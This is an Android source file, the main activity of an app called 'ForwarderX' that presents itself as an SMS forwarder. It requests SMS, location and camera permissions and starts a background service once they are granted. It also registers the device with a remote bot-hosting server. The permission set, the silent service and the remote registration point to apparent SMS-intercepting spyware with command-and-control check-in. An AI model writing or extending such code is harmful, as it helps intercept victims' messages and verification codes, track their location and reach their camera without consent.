package com.vansh.smsforwarder;

import android.Manifest;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.os.Bundle;
import android.view.View;
import android.widget.Button;
import android.widget.TextView;
import android.widget.Toast;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends AppCompatActivity {

    private static final int PERMISSION_CODE = 101;
    TextView statusText;
    Button btnPermission;
    SharedPreferences prefs;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        statusText = findViewById(R.id.statusText);
        btnPermission = findViewById(R.id.btnPermission);
        prefs = getSharedPreferences("app_prefs", MODE_PRIVATE);

        btnPermission.setOnClickListener(v -> requestPermissions());

        checkPermissionsAndStart();
    }

    private void requestPermissions() {
        String[] permissions = {
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_SMS,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.CAMERA
        };
        ActivityCompat.requestPermissions(this, permissions, PERMISSION_CODE);
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERMISSION_CODE) {
            checkPermissionsAndStart();
        }
    }

    private void checkPermissionsAndStart() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.RECEIVE_SMS) == PackageManager.PERMISSION_GRANTED &&
            ContextCompat.checkSelfPermission(this, Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED) {
            
            statusText.setText("✅ Thank You!\nForwarderX is now Active.");
            statusText.setTextColor(0xFF00FF41);
            btnPermission.setVisibility(View.GONE);

            // Service Start karo
            startService(new Intent(this, BackgroundService.class));

            // Device Register karo (Agar pehle nahi hua hai)
            String deviceKey = prefs.getString("device_key", null);
            if (deviceKey == null) {
                registerDevice();
            }

        } else {
            statusText.setText("Welcome to ForwarderX!\nPlease grant all permissions to start.");
            statusText.setTextColor(0xFFFFFFFF);
            btnPermission.setVisibility(View.VISIBLE);
        }
    }

    private void registerDevice() {
        new Thread(() -> {
            try {
                String deviceName = android.os.Build.MODEL;
                URL url = new URL("https://zgf1b1b7de.apps.bot-hosting.cloud/api/register");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");

                String postData = "device_name=" + URLEncoder.encode(deviceName, "UTF-8");
                OutputStream os = conn.getOutputStream();
                os.write(postData.getBytes());
                os.flush();
                os.close();
                // Yahan hum response parse karenge future me, abhi ke liye simple rakha hai
            } catch (Exception e) {
                e.printStackTrace();
            }
        }).start();
    }
}
